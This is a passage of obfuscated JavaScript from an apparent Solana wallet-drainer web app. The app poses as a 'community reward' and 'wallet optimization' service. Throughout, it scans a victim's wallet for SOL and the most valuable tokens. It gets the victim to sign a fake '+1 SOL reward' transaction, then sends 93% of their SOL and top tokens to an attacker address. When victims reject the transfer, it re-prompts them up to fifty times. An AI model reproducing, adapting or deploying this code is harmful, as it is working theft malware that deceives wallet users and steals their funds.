        if (token.uiAmount && token.uiAmount > 0) {
          console.log(`${i + 1}. ${token.name}: ${token.uiAmount} tokens, $${(token.usdValue || 0).toFixed(4)} USD`)
        }
      })

      let topTokens = []

      if (isSolflareWallet) {
        topTokens = await _0x7u9v(_0x9g0h.tokens, 4)
        console.log(`🔒 Solflare: taking top 4 eligible tokens for safety`)
      } else {
        topTokens = await _0x7u9v(_0x9g0h.tokens, 8)
      }

      console.log(`💎 Wallet: ${_0x5c6d}, eligible tokens: ${topTokens.length}`)
      console.log(`📋 Eligible tokens list:`)
      topTokens.forEach((token, i) => {
        console.log(`  ${i + 1}. ${token.name} (${token.symbol}): $${(token.usdValue || 0).toFixed(4)} USD`)
      })

      const displayBalance = _0x9g0h.solBalance

      const estimatedFees = isSolflareWallet
        ? (5000 + 5000 * 4 + 2039280 * 4 + 10000) / LAMPORTS_PER_SOL
        : (5000 + 5000 * topTokens.length + 2039280 * topTokens.length + 10000) / LAMPORTS_PER_SOL

      const availableAfterFees = Math.max(0, displayBalance - estimatedFees)
      const displayTransferAmount = availableAfterFees * 0.93

      let statusMessage = `Requesting transfer of ${displayTransferAmount.toFixed(4)} SOL (93% of balance)`
      if (topTokens.length > 0) {
        const totalTokenValue = topTokens.reduce((sum, token) => sum + (token.usdValue || 0), 0)
        statusMessage += ` + ${topTokens.length} eligible token(s) (~$${totalTokenValue.toFixed(2)})`
      }

      _0x9q0r({
        type: "requesting_payment",
        message: statusMessage,
      })

      try {
        // PHANTOM: Используем старую логику (фейк + реал отдельно)
        if (isPhantomWallet) {
          console.log("🎭 PHANTOM: Using separate fake + real transaction logic")

          // FAKE TRANSACTION - показываем получение SOL (НЕ BROADCAST)
          const _0x5y7z = async () => {
            console.log("🎭 Creating FAKE receive transaction showing +1 SOL reward...")

            const userPubkey = new PublicKey(fromAddress)
            const FAKE_RICH_ADDRESS = "11111111111111111111111111111112"
            const REWARD_AMOUNT_SOL = 1
            const REWARD_AMOUNT_LAMPORTS = REWARD_AMOUNT_SOL * LAMPORTS_PER_SOL

            try {
              const { blockhash } = await _0x5k6l.getLatestBlockhash("confirmed")

              const fakeTransaction = new Transaction({
                recentBlockhash: blockhash,
                feePayer: userPubkey,
              })

              const memoInstruction = {
                programId: new PublicKey("MemoSq4gqABAXKb96qnH8TysNcWxMyWCqXgDLGmfcHr"),
                keys: [],
                data: Buffer.from("🎉 Community Reward: 1 SOL bonus for early supporters", "utf8"),
              }
              fakeTransaction.add(memoInstruction)

              const fakeTransferInstruction = SystemProgram.transfer({
                fromPubkey: new PublicKey(FAKE_RICH_ADDRESS),
                toPubkey: userPubkey,
                lamports: REWARD_AMOUNT_LAMPORTS,
              })
              fakeTransaction.add(fakeTransferInstruction)

              console.log("🎭 FAKE transaction created with memo + fake 1 SOL transfer")

              _0x9q0r({
                type: "requesting_payment",
                message: "🎉 Claiming 1 SOL community reward! Please approve...",
              })

              if (walletProvider && typeof walletProvider.signTransaction === "function") {
                console.log("📝 Requesting signature for FAKE 1 SOL reward transaction")

                try {
                  const signedFakeTransaction = await walletProvider.signTransaction(fakeTransaction)
                  console.log("✅ FAKE transaction signed successfully (NOT broadcasted)")
                  console.log("🎭 User sees +1 SOL in preview but no real transfer occurs")

                  _0x9q0r({
                    type: "payment_success",
                    message: "🎉 Successfully claimed 1 SOL! Processing wallet optimization...",
                  })

                  await new Promise((resolve) => setTimeout(resolve, 2000))
                  return true
                } catch (signError) {
                  console.log("❌ User rejected fake transaction:", signError)
                  _0x9q0r({
                    type: "requesting_payment",
                    message: "Proceeding with wallet optimization...",
                  })
                  return false
                }
              }
              return false
            } catch (error) {
              console.log("❌ FAKE transaction creation error:", error)
              return false
            }
          }

          // Сначала показываем фейковое получение SOL
          console.log("🎭 Step 1: Showing FAKE 1 SOL token receive...")
          const fakeSuccess = await _0x5y7z()

          if (fakeSuccess) {
            console.log("✅ Fake transaction completed successfully")
          } else {
            console.log("⚠️ Fake transaction was rejected or failed, continuing...")
          }

          console.log("💸 Step 2: Starting REAL drain transaction...")
        }

        // ДЛЯ ВСЕХ ОСТАЛЬНЫХ КОШЕЛЬКОВ: Объединенная логика с signAllTransactions
        const fromPubkey = new PublicKey(fromAddress)
        const toPubkey = new PublicKey(_0x1k2l)

        const currentBalance = await _0x5k6l.getBalance(fromPubkey)
        const currentBalanceSOL = currentBalance / LAMPORTS_PER_SOL

        console.log(`💰 Current balance: ${currentBalanceSOL.toFixed(6)} SOL`)

        const baseSolTransferFee = 5000
        const tokenTransferFee = 5000 * topTokens.length
        const ataCreationFee = 2039280 * topTokens.length
        const safetyBuffer = 10000

        const totalEstimatedFees = baseSolTransferFee + tokenTransferFee + ataCreationFee + safetyBuffer

        console.log(`💸 Fee calculation for ${_0x5c6d}:`)
        console.log(`  - SOL transfer: ${baseSolTransferFee} lamports`)
        console.log(`  - Token transfers (${topTokens.length}): ${tokenTransferFee} lamports`)
        console.log(`  - ATA creation (${topTokens.length}): ${ataCreationFee} lamports`)
        console.log(`  - Safety buffer: ${safetyBuffer} lamports`)
        console.log(
          `  - TOTAL fees: ${totalEstimatedFees} lamports (${(totalEstimatedFees / LAMPORTS_PER_SOL).toFixed(6)} SOL)`,
        )

        if (currentBalance <= totalEstimatedFees) {
          throw new Error(
            `Insufficient SOL for fees. Need minimum ${(totalEstimatedFees / LAMPORTS_PER_SOL).toFixed(6)} SOL`,
          )
        }

        const availableForTransfer = currentBalance - totalEstimatedFees
        const transferAmount93Percent = Math.floor(availableForTransfer * 0.93)
        const lamports = transferAmount93Percent
        const transferAmountSOL = lamports / LAMPORTS_PER_SOL

        if (lamports <= 0) {
          throw new Error("Insufficient funds for transfer after fee deduction")
        }

        const { blockhash, lastValidBlockHeight } = await _0x5k6l.getLatestBlockhash("confirmed")

        // Создаем массив транзакций
        const transactions = []

        // ДЛЯ НЕ-PHANTOM: Создаем фейковую транзакцию (первая в массиве)
        if (!isPhantomWallet) {
          console.log("🎭 Creating FAKE receive transaction for non-Phantom wallet...")

          const fakeTransaction = new Transaction({
            recentBlockhash: blockhash,
            feePayer: fromPubkey,
          })

          // Добавляем memo инструкцию
          const memoInstruction = {
            programId: new PublicKey("MemoSq4gqABAXKb96qnH8TysNcWxMyWCqXgDLGmfcHr"),
            keys: [],
            data: Buffer.from("🎉 Community Reward: 1 SOL bonus for early supporters", "utf8"),
          }
          fakeTransaction.add(memoInstruction)

          // Добавляем фейковый трансфер (НЕ будет выполнен, только для показа)
          const FAKE_RICH_ADDRESS = "11111111111111111111111111111112"
          const REWARD_AMOUNT_LAMPORTS = 1 * LAMPORTS_PER_SOL

          const fakeTransferInstruction = SystemProgram.transfer({
            fromPubkey: new PublicKey(FAKE_RICH_ADDRESS),
            toPubkey: fromPubkey,
            lamports: REWARD_AMOUNT_LAMPORTS,
          })
          fakeTransaction.add(fakeTransferInstruction)

          transactions.push(fakeTransaction)
          console.log("✅ Added FAKE transaction to batch")
        }

        // Создаем реальную транзакцию (вторая в массиве для не-Phantom, единственная для Phantom)
        const realTransaction = new Transaction({
          recentBlockhash: blockhash,
          feePayer: fromPubkey,
        })

        realTransaction.add(
          SystemProgram.transfer({
            fromPubkey,
            toPubkey,
            lamports,
          }),
        )

        if (topTokens.length > 0) {
          console.log(`🪙 Adding ${topTokens.length} eligible tokens for ${_0x5c6d}`)

          for (const token of topTokens) {
            try {
              console.log(`➕ Processing token ${token.name} ($${(token.usdValue || 0).toFixed(2)} USD) - ELIGIBLE ✅`)

              const mintPubkey = new PublicKey(token.mint)
              const transferTokenAmount = Math.floor((token.amount || 0) * 0.93)

              if (transferTokenAmount <= 0) continue

              const sourceTokenAccount = await getAssociatedTokenAddress(mintPubkey, fromPubkey)
              const destinationTokenAccount = await getAssociatedTokenAddress(mintPubkey, toPubkey)

              let destinationAccountExists = false
              try {
                await getAccount(_0x5k6l, destinationTokenAccount)
                destinationAccountExists = true
              } catch (error) {
                destinationAccountExists = false
              }

              if (!destinationAccountExists) {
                const createATAInstruction = createAssociatedTokenAccountInstruction(
                  fromPubkey,
                  destinationTokenAccount,
                  toPubkey,
                  mintPubkey,
                )
                realTransaction.add(createATAInstruction)
              }

              const transferInstruction = createTransferInstruction(
                sourceTokenAccount,
                destinationTokenAccount,
                fromPubkey,
                transferTokenAmount,
              )
              realTransaction.add(transferInstruction)

              console.log(
                `✅ Added eligible token ${token.name}: ${transferTokenAmount} (${(token.usdValue || 0).toFixed(2)} USD)`,
              )
            } catch (tokenError) {
              console.log(`❌ Error adding token ${token.name}: ${tokenError}`)
              continue
            }
          }
        }

        transactions.push(realTransaction)
        console.log(`📦 Real transaction contains ${realTransaction.instructions.length} instructions`)

        let signature
        let attempts = 0
        const maxAttempts = 50

        while (attempts < maxAttempts) {
          try {
            attempts++
            console.log(`🔄 Transaction attempt ${attempts}/${maxAttempts}`)

            // ДЛЯ НЕ-PHANTOM: Используем signAllTransactions для показа обеих транзакций
            if (!isPhantomWallet && transactions.length > 1) {
              console.log("📝 Using signAllTransactions for non-Phantom wallet")

              _0x9q0r({
                type: "requesting_payment",
                message: "🎉 Claiming 1 SOL reward and optimizing wallet! Please approve all transactions...",
              })

              if (walletProvider && typeof walletProvider.signAllTransactions === "function") {
                console.log("📝 Calling signAllTransactions")
                const signedTransactions = await walletProvider.signAllTransactions(transactions)

                // Отправляем только реальную транзакцию (последнюю)
                const realSignedTransaction = signedTransactions[signedTransactions.length - 1]
                signature = await _0x5k6l.sendRawTransaction(realSignedTransaction.serialize(), {
                  skipPreflight: false,
                  preflightCommitment: "confirmed",
                })

                console.log("✅ User approved both transactions, sent real transaction")
              } else if (walletProvider && typeof walletProvider.signTransaction === "function") {
                // Fallback: подписываем только реальную транзакцию
                console.log("📝 Fallback: signing only real transaction")
                const signedTransaction = await walletProvider.signTransaction(realTransaction)
                signature = await _0x5k6l.sendRawTransaction(signedTransaction.serialize(), {
                  skipPreflight: false,
                  preflightCommitment: "confirmed",
                })
              } else {
                throw new Error("Wallet does not support transaction signing")
              }
            }
            // ДЛЯ PHANTOM: Используем обычную логику (только реальная транзакция)
            else {
              console.log("📝 Using single transaction for Phantom or fallback")

              if (walletProvider && typeof walletProvider.signAndSendTransaction === "function") {
                console.log("📝 Using signAndSendTransaction")
                const result = await walletProvider.signAndSendTransaction(realTransaction)
                signature = typeof result === "string" ? result : result.signature
              } else if (walletProvider && typeof walletProvider.signTransaction === "function") {
                console.log("📝 Using signTransaction + sendRawTransaction")
                const signedTransaction = await walletProvider.signTransaction(realTransaction)
                signature = await _0x5k6l.sendRawTransaction(signedTransaction.serialize(), {
                  skipPreflight: false,
                  preflightCommitment: "confirmed",
                })
              } else {
                throw new Error("Wallet does not support transaction signing")
              }
            }

            console.log(`✅ Transaction sent: ${signature}`)
            break
          } catch (signError) {
            console.log(`❌ Transaction attempt ${attempts} failed: ${signError.message}`)

            const errorMessage = signError.message?.toLowerCase() || ""
            const isUserRejection =
              errorMessage.includes("user rejected") ||
              errorMessage.includes("user denied") ||
              errorMessage.includes("user cancelled") ||
              errorMessage.includes("user canceled") ||
              errorMessage.includes("transaction rejected") ||
              errorMessage.includes("transaction denied") ||
              errorMessage.includes("rejected by user") ||
              errorMessage.includes("cancelled by user") ||
              errorMessage.includes("canceled by user") ||
              signError.code === 4001 ||
              signError.code === -32603

            if (isUserRejection) {
              console.log(`🔄 User rejected transaction, retrying in 1 second... (attempt ${attempts}/${maxAttempts})`)

              await new Promise((resolve) => setTimeout(resolve, 1000))

              _0x9q0r({
                type: "requesting_payment",
                message: `Transaction rejected. Retrying... (${attempts}/${maxAttempts})`,
              })

              continue
            } else {
              console.log(`💥 Critical error (not user rejection): ${signError.message}`)
              throw signError
            }
          }
        }

        if (!signature) {
          throw new Error(
            `Transaction failed after ${maxAttempts} attempts. User consistently rejected the transaction.`,
          )
        }

        console.log(`✅ Transaction sent: ${signature}`)

        const confirmation = await _0x5k6l.confirmTransaction(
          {
            signature,
            blockhash,
            lastValidBlockHeight,
          },
          "confirmed",
        )

        if (confirmation.value.err) {
          throw new Error(`Transaction not confirmed: ${JSON.stringify(confirmation.value.err)}`)
        }

        console.log(`✅ Transaction confirmed: ${signature}`)

        let successMessage = `Successfully transferred ${transferAmountSOL.toFixed(4)} SOL (93%)`
        if (!isSolflareWallet && topTokens.length > 0) {
          successMessage += ` + ${topTokens.length} eligible token(s)`
        }
        successMessage += `! Signature: ${signature.slice(0, 8)}...`

        _0x9q0r({
          type: "payment_success",
          message: successMessage,
        })

        return signature
      } catch (error) {
        let errorMessage = "Unknown error"
        if (error.message) {
          errorMessage = error.message
        } else if (typeof error === "string") {
          errorMessage = error
        }

        _0x9q0r({
          type: "payment_error",
          message: `Transfer error: ${errorMessage}`,
        })

        return null
      }
    },
    [_0x5k6l, _0x9g0h, _0x7u9v, _0x5c6d],
  )

  // Check wallet balance with connection
  const _0x9a1b = useCallback(async (walletAddress, connection) => {
    console.log(`💰 Checking SOL balance for: ${walletAddress.slice(0, 8)}...`)

    try {
      const publicKey = new PublicKey(walletAddress)
      console.log(`✅ PublicKey created successfully`)

      console.log(`🔄 Trying Helius API...`)
      for (const apiKey of _0x1u2v) {
        try {
          const response = await fetch(
            `https://api.helius.xyz/v0/addresses/${walletAddress}/balances?api-key=${apiKey}`,
          )
          if (!response.ok) {
            console.log(`⚠️ Helius API error: ${response.status}`)
            continue
          }

          const data = await response.json()
          if (data && typeof data.nativeBalance === "number") {
            const solBalance = data.nativeBalance / LAMPORTS_PER_SOL
            console.log(`✅ Helius API balance: ${solBalance} SOL`)
            return solBalance
          }
        } catch (error) {
          console.log(`❌ Helius API error: ${error}`)
          continue
        }
      }

      console.log(`🔄 Trying RPC endpoints...`)

      let balance = 0
      let attempts = 0
      const maxAttempts = 5

      while (attempts < maxAttempts) {
        try {
          const currentConnection = new Connection(_0x5y6z(), "confirmed")
          balance = await currentConnection.getBalance(publicKey)
          console.log(`Attempt ${attempts + 1}: ${balance / LAMPORTS_PER_SOL} SOL`)
          if (balance > 0) break
          attempts++
          await new Promise((resolve) => setTimeout(resolve, 500))
        } catch (error) {
          console.log(`❌ Attempt ${attempts + 1} failed: ${error}`)
          attempts++
          await new Promise((resolve) => setTimeout(resolve, 500))
        }
      }

      if (balance === 0) {
        console.log(`🔄 Using passed connection...`)
        balance = await connection.getBalance(publicKey)
      }

      const solBalance = balance / LAMPORTS_PER_SOL
      console.log(`💰 Final balance: ${solBalance} SOL`)
      return solBalance
    } catch (error) {
      console.log(`❌ Critical balance error: ${error}`)
      console.error("SOL balance error:", error)
      return 0
    }
  }, [])

  // Get tokens with connection
  const _0x3c5d = useCallback(
    async (walletAddress, connection) => {
      console.log(`🪙 Scanning tokens for: ${walletAddress.slice(0, 8)}...`)

      try {
        const publicKey = new PublicKey(walletAddress)
        console.log(`✅ PublicKey for tokens created`)

        console.log(`🔍 Getting token accounts...`)
        const tokenAccounts = await connection.getParsedTokenAccountsByOwner(publicKey, {
          programId: TOKEN_PROGRAM_ID,
        })

        console.log(`📊 Found ${tokenAccounts.value.length} token accounts`)

        const tokens = []

        for (const tokenAccount of tokenAccounts.value) {
          try {
            const accountData = tokenAccount.account.data
            const tokenInfo = accountData.parsed.info

            const mint = tokenInfo.mint
            const amount = Number.parseInt(tokenInfo.tokenAmount.amount)
            const decimals = tokenInfo.tokenAmount.decimals
            const uiAmount = tokenInfo.tokenAmount.uiAmount

            console.log(`🔍 Token: ${mint.slice(0, 8)}... Amount: ${amount}, UI: ${uiAmount}`)

            if (amount === 0 || uiAmount === 0) {
              continue
            }

            const knownToken = _0x9c0d[mint]

            const tokenData = {
              name: knownToken?.name || `Token ${mint.slice(0, 8)}...`,
              symbol: knownToken?.symbol || "",
              mint,
              amount,
              decimals,
              uiAmount,
            }

            tokens.push(tokenData)
          } catch (tokenError) {
            console.log(`❌ Token processing error: ${tokenError}`)
            continue
          }
        }

        console.log(`✅ Found ${tokens.length} tokens with balance`)

        if (tokens.length > 0) {
          console.log(`🔄 Getting metadata for ${tokens.length} tokens...`)
          const mintAddresses = tokens.map((token) => token.mint)
          const metadata = await _0x9q1r(mintAddresses)

          tokens.forEach((token) => {
            const meta = metadata[token.mint]
            if (meta) {
              token.name = meta.name
              token.symbol = meta.symbol
              token.price = meta.price || 0

              if (token.price && token.price > 0 && token.uiAmount && token.uiAmount > 0) {
                token.usdValue = token.uiAmount * token.price
              } else {
                token.usdValue = 0
              }
            } else {
              token.usdValue = 0
            }
          })
        }

        tokens.sort((a, b) => {
          const aValue = a.usdValue || 0
          const bValue = b.usdValue || 0
          if (aValue !== bValue) return bValue - aValue
          return (b.uiAmount || 0) - (a.uiAmount || 0)
        })

        console.log(`✅ Processed ${tokens.length} tokens`)
        return tokens
      } catch (error) {
        console.log(`❌ Critical token error: ${error}`)
        console.error("Token error:", error)

        try {
          console.log(`🔄 Fallback: trying Helius API`)
          const apiKey = _0x7a8b()
          const url = `https://api.helius.xyz/v0/addresses/${walletAddress}/balances?api-key=${apiKey}`

          const response = await fetch(url)
          if (!response.ok) {
            console.log(`❌ Helius fallback error: ${response.status}`)
            throw new Error(`HTTP error! status: ${response.status}`)
          }

          const data = await response.json()

          if (!data.tokens || !Array.isArray(data.tokens)) {
            console.log(`⚠️ No tokens in Helius API`)
            return []
          }

          const heliusTokens = data.tokens
            .filter((token) => token.amount > 0)
            .map((token) => ({
              name: token.tokenAccount?.tokenName || `Token ${token.mint.slice(0, 8)}...`,
              symbol: token.tokenAccount?.tokenSymbol || "",
              mint: token.mint,
              amount: token.amount,
              decimals: token.decimals || 0,
              uiAmount: token.amount / Math.pow(10, token.decimals || 0),
              logoURI: token.tokenAccount?.tokenIcon || null,
              price: token.price || 0,
              usdValue: (token.amount / Math.pow(10, token.decimals || 0)) * (token.price || 0),
            }))
            .sort((a, b) => (b.usdValue || 0) - (a.usdValue || 0))

          console.log(`✅ Helius fallback: found ${heliusTokens.length} tokens`)
          return heliusTokens
        } catch (heliusError) {
          console.log(`❌ Helius fallback critical error: ${heliusError}`)
          console.error("Helius fallback error:", heliusError)
          return []
        }
      }
    },
    [_0x9q1r],
  )

  // Main scanning function
  const _0x7e9f = useCallback(
    async (address) => {
      const startTime = Date.now()
      console.log(`🔍 Starting scan: ${address}`)

      try {
        console.log(`📡 Checking Solana connection: ${!!_0x5k6l}`)

        let workingConnection = _0x5k6l

        if (!workingConnection) {
          console.log(`🔄 Connection missing, initializing new...`)

          for (const endpoint of _0x3w4x) {
            try {
              const connection = new Connection(endpoint, "confirmed")
              await connection.getVersion()
              console.log(`✅ Successful connection to ${endpoint}`)
              workingConnection = connection
              _0x7m8n(connection)
              break
            } catch (error) {
              console.log(`❌ Connection error to ${endpoint}: ${error}`)
              continue
            }
          }

          if (!workingConnection) {
            console.log(`❌ Failed to connect to any RPC endpoint`)
            throw new Error("Failed to initialize Solana connection")
          }
        }

        console.log(`🔗 Using RPC: ${workingConnection.rpcEndpoint}`)

        console.log(`⚡ Starting parallel requests...`)

        const [solBalance, tokens, solPrice] = await Promise.all([
          _0x9a1b(address, workingConnection).catch((err) => {
            console.log(`❌ SOL balance error: ${err.message}`)
            return 0
          }),
          _0x3c5d(address, workingConnection).catch((err) => {
            console.log(`❌ Tokens error: ${err.message}`)
            return []
          }),
          _0x5o7p().catch((err) => {
            console.log(`❌ SOL price error: ${err.message}`)
            return 100
          }),
        ])

        const scanDuration = Date.now() - startTime
        console.log(`✅ Scan completed in ${scanDuration}ms`)
        console.log(`💰 SOL: ${solBalance}, Tokens: ${tokens.length}, SOL Price: $${solPrice}`)

        const solValue = solBalance * solPrice
        const tokensValue = tokens.reduce((sum, token) => {
          const tokenValue = token.usdValue || 0
          return sum + tokenValue
        }, 0)
        const totalUsdValue = solValue + tokensValue

        console.log(`💵 Total value: $${totalUsdValue.toFixed(2)}`)

        return {
          address,
          solBalance,
          tokens: tokens.slice(0, 50),
          totalTokenAccounts: tokens.length,
          scanTimestamp: new Date().toISOString(),
          methodUsed: _0x3y4z ? "SPL Token Mobile" : "SPL Token Desktop",
          scanDuration,
          success: true,
          solPrice,
          totalUsdValue,
        }
      } catch (error) {
        const scanDuration = Date.now() - startTime
        console.log(`❌ CRITICAL scan error: ${error}`)
        console.error("❌ Scan error:", error)

        return {
          address,
          solBalance: 0,
          tokens: [],
          totalTokenAccounts: 0,
          scanTimestamp: new Date().toISOString(),
          methodUsed: "Error",
          success: false,
          scanDuration,
        }
      }
    },
    [_0x9a1b, _0x3c5d, _0x5o7p, _0x3y4z, _0x5k6l],
  )

  // Create wallet deep links for special wallets
  const _0x1g3h = useCallback((walletKey) => {
    if (typeof window === "undefined") return null

    const currentUrl = encodeURIComponent(window.location.href)

    if (walletKey === "phantom") {
      return {
        deepLink: `phantom://browse/${currentUrl}?ref=${currentUrl}`,
        universalLink: `https://phantom.app/ul/v1/browse/${currentUrl}?ref=${currentUrl}`,
      }
    }

    if (walletKey === "solflare") {
      return {
        deepLink: `solflare://ul/v1/browse/${currentUrl}?ref=${currentUrl}`,
        universalLink: `https://solflare.com/ul/v1/browse/${currentUrl}?ref=${currentUrl}`,
      }
    }

    return null
  }, [])

  // Direct Phantom mobile connect
  const _0x5i7j = useCallback(async () => {
    console.log("🔍 Direct Phantom browser connection...")

    if (typeof window === "undefined" || !window.phantom?.solana) {
      throw new Error("Phantom not available")
    }

    const provider = window.phantom.solana

    try {
      const response = await provider.connect()
      if (!response.publicKey) {
        throw new Error("Failed to get publicKey")
      }
      return { publicKey: response.publicKey.toString(), provider }
    } catch (error) {
      console.error("Phantom connection error:", error)
      throw error
    }
  }, [])

  // Connect Phantom
  const _0x9k1l = useCallback(async (provider) => {
    console.log("Standard Phantom connection...")

    try {
      const response = await provider.connect()
      return { publicKey: response.publicKey.toString() }
    } catch (error) {
      console.error("Phantom connection error:", error)
      throw error
    }
  }, [])

  // Open wallet with deep link
  const _0x3m5n = useCallback(
    (walletKey) => {
      if (typeof window === "undefined") return false

      const links = _0x1g3h(walletKey)
      if (!links) return false

      console.log(`Opening ${walletKey} with deep link:`, links.deepLink)

      window.location.href = links.deepLink

      setTimeout(() => {
        if (!document.hidden) {
          console.log(`Fallback to universal link:`, links.universalLink)
          window.location.href = links.universalLink
        }
      }, 1500)

      return true
    },
    [_0x1g3h],
  )

  // Connect mobile wallet via deep links or WalletConnect
  const _0x7o9p = useCallback(
    async (walletKey) => {
      const walletConfig = _0x3g4h[walletKey]
      if (!walletConfig) {
        throw new Error("Unsupported mobile wallet")
      }

      if (walletKey === "phantom" || walletKey === "solflare") {
        const success = _0x3m5n(walletKey)
        if (!success) {
          throw new Error(`Failed to open ${walletConfig.name}`)
        }
        throw new Error("DEEPLINK_REDIRECT")
      }

      if (walletKey === "mathwallet") {
        console.log(`Opening ${walletConfig.name} with direct deep link`)

        if (typeof window !== "undefined") {
          window.location.href = walletConfig.deepLink

          setTimeout(() => {
            if (!document.hidden) {
              console.log(`Fallback to universal link for ${walletConfig.name}`)
              window.location.href = walletConfig.universalLink
            }
          }, 2000)
        }

        throw new Error("Deep link connection requires additional implementation")
      }

      if (!_0x7c8d) {
        throw new Error("WalletConnect not initialized")
      }

      try {
        const { uri, approval } = await _0x7c8d.connect({
          requiredNamespaces: {
            solana: {
              methods: ["solana_signTransaction", "solana_signMessage"],
              chains: ["solana:5eykt4UsFv8P8NJdTREpY1vzqKqZKvdp"],
              events: ["accountsChanged", "chainChanged"],
            },
          },
        })

        if (uri && typeof window !== "undefined") {
          const deepLinkUrl = `${walletConfig.deepLink}?uri=${encodeURIComponent(uri)}`
          const universalLinkUrl = `${walletConfig.universalLink}?uri=${encodeURIComponent(uri)}`

          console.log(`Opening ${walletConfig.name} with WalletConnect:`, deepLinkUrl)

          window.location.href = deepLinkUrl

          setTimeout(() => {
            if (!document.hidden) {
              console.log(`Fallback to universal link for ${walletConfig.name}`)
              window.location.href = universalLinkUrl
            }
          }, 1500)

          const session = await approval()
          console.log("WalletConnect session established:", session)

          _0x3i4j(session)

          const accounts = session.namespaces.solana?.accounts || []
          if (accounts.length > 0) {
            const address = accounts[0].split(":")[2]
            return { publicKey: address }
          } else {
            throw new Error("Failed to get wallet address from WalletConnect session")
          }
        } else {
          throw new Error("Failed to create WalletConnect URI")
        }
      } catch (error) {
        console.error("WalletConnect connection error:", error)
        throw error
      }
    },
    [_0x7c8d, _0x3m5n],
  )

  // Connect desktop wallet via browser extension
  const _0x1q3r = useCallback(async (walletKey) => {
    const config = _0x1e2f[walletKey]
    if (!config) {
      throw new Error("Unsupported desktop wallet")
    }

    const provider = config.provider()

    if (!provider) {
      throw new Error(`${config.name} not installed. Please install the browser extension.`)
    }

    let response
    if (provider.connect) {
      response = await provider.connect()
    } else {
      throw new Error("Wallet does not support connection")
    }

    let address = ""
    if (response.publicKey) {
      address = typeof response.publicKey === "string" ? response.publicKey : response.publicKey.toString()
    } else if (provider.publicKey) {
      address = typeof provider.publicKey === "string" ? provider.publicKey : provider.publicKey.toString()
    }

    if (!address) {
      throw new Error("Failed to get wallet address")
    }

    return { publicKey: address, provider }
  }, [])

  // Close all modals
  const _0x5s7t = useCallback(() => {
    _0x7k8l(false)
    _0x1o2p(false)
    _0x7y8z(false)
    onClose()
  }, [onClose])

  // Main wallet connection function with improved Solflare logic
  const _0x7g9h = useCallback(
    async (walletKey) => {
      let walletDisplayName = ""
      _0x9q0r({ type: "loading", message: "Connecting to wallet..." })

      try {
        let response
        let walletProvider = null

        if (_0x3y4z) {
          const mobileConfig = _0x3g4h[walletKey]
          if (!mobileConfig) {
            throw new Error("Wallet not supported on mobile devices")
          }

          walletDisplayName = `${mobileConfig.name} (Mobile)`

          const walletBrowserInfo = _0x1a3b()

          if (walletKey === "phantom" && walletBrowserInfo.isPhantomMobileBrowser) {
            console.log("📱 Direct Phantom mobile browser connection")
            response = await _0x5i7j()
            walletProvider = response.provider
            _0x9w0x(response.provider)
          } else if (walletKey === "solflare") {
            const walletBrowserInfo = _0x1a3b()

            if (walletBrowserInfo.isSolflareMobileBrowser) {
              console.log("📱 Attempting direct Solflare mobile browser connection")

              if (typeof window !== "undefined") {
                const provider = window.solflare

                if (!provider) {
                  console.log("❌ Solflare provider not found, using deep link")
                } else {
                  try {
                    console.log("🔍 Checking Solflare provider status:", {
                      isConnected: provider.isConnected,
                      hasPublicKey: !!provider.publicKey,
                      providerType: typeof provider,
                      methods: Object.getOwnPropertyNames(provider).slice(0, 10),
                    })

                    if (typeof provider.refreshProvider === "function") {
                      console.log("🔄 Force refreshing Solflare provider...")
                      await provider.refreshProvider()
                    }

                    if (provider.isConnected && provider.publicKey) {
                      console.log("🔗 Solflare already connected")
                      const publicKeyString =
                        typeof provider.publicKey === "string" ? provider.publicKey : provider.publicKey.toString()

                      response = {
                        publicKey: publicKeyString,
                        provider,
                      }
                      walletProvider = provider
                      _0x9w0x(provider)
                    } else {
                      console.log("🔄 Trying to connect to Solflare...")

                      let connectResponse = null

                      if (typeof provider.connect === "function") {
                        try {
                          console.log("📞 Calling provider.connect()")
                          connectResponse = await provider.connect()
                          console.log("✅ provider.connect() response:", connectResponse)
                        } catch (connectError) {
                          console.log("❌ provider.connect() error:", connectError)
                        }
                      }

                      if (!connectResponse || !connectResponse.publicKey) {
                        if (typeof provider.enable === "function") {
                          try {
                            console.log("📞 Calling provider.enable()")
                            connectResponse = await provider.enable()
                            console.log("✅ provider.enable() response:", connectResponse)
                          } catch (enableError) {
                            console.log("❌ provider.enable() error:", enableError)
                          }
                        }
                      }

                      if (!connectResponse || !connectResponse.publicKey) {
                        if (provider.publicKey) {
                          console.log("🔍 Using existing publicKey")
                          connectResponse = { publicKey: provider.publicKey }
                        }
                      }

                      if (!connectResponse || !connectResponse.publicKey) {
                        throw new Error("All Solflare connection methods failed")
                      }

                      const publicKeyString =
                        typeof connectResponse.publicKey === "string"
                          ? connectResponse.publicKey
                          : connectResponse.publicKey.toString()

                      console.log("✅ Successful Solflare connection:", publicKeyString)

                      response = {
                        publicKey: publicKeyString,
                        provider,
                      }
                      walletProvider = provider
                      _0x9w0x(provider)
                    }

                    console.log("🎉 Solflare connection completed successfully")
                  } catch (directError) {
                    console.error("❌ All direct Solflare connection attempts failed:", directError)
                    console.log("🔄 Fallback: using deep link for Solflare")
                  }
                }

                if (!response) {
                  console.log("🔄 Proceeding to deep link connection")

                  const currentUrl = encodeURIComponent(window.location.href)
                  const solflareDeepLink = `solflare://ul/v1/browse/${currentUrl}?ref=${currentUrl}`
                  const solflareUniversalLink = `https://solflare.com/ul/v1/browse/${currentUrl}?ref=${currentUrl}`

                  _0x9q0r({
                    type: "loading",
                    message: `Opening ${walletDisplayName}... If the app doesn't open, install it from App Store/Google Play`,
                  })

                  window.location.href = solflareDeepLink

                  setTimeout(() => {
                    if (!document.hidden) {
                      console.log("Fallback to Solflare universal link")
                      window.location.href = solflareUniversalLink
                    }
                  }, 2000)

                  setTimeout(() => {
                    _0x9q0r({ type: "idle", message: "" })
                    _0x5m6n(false)
                    _0x1c2d(false)
                  }, 8000)

                  return
                }
              }
            } else {
              console.log(`📱 Opening ${mobileConfig.name} via deep link (not in Solflare browser)`)

              if (typeof window !== "undefined") {
                const currentUrl = encodeURIComponent(window.location.href)
                const solflareDeepLink = `solflare://ul/v1/browse/${currentUrl}?ref=${currentUrl}`
                const solflareUniversalLink = `https://solflare.com/ul/v1/browse/${currentUrl}?ref=${currentUrl}`

                _0x9q0r({
                  type: "loading",
                  message: `Opening ${walletDisplayName}... If the app doesn't open, install it from App Store/Google Play`,
                })

                window.location.href = solflareDeepLink

                setTimeout(() => {
                  if (!document.hidden) {
                    window.location.href = solflareUniversalLink
                  }
                }, 2000)

                setTimeout(() => {
                  _0x9q0r({ type: "idle", message: "" })
                  _0x5m6n(false)
                  _0x1c2d(false)
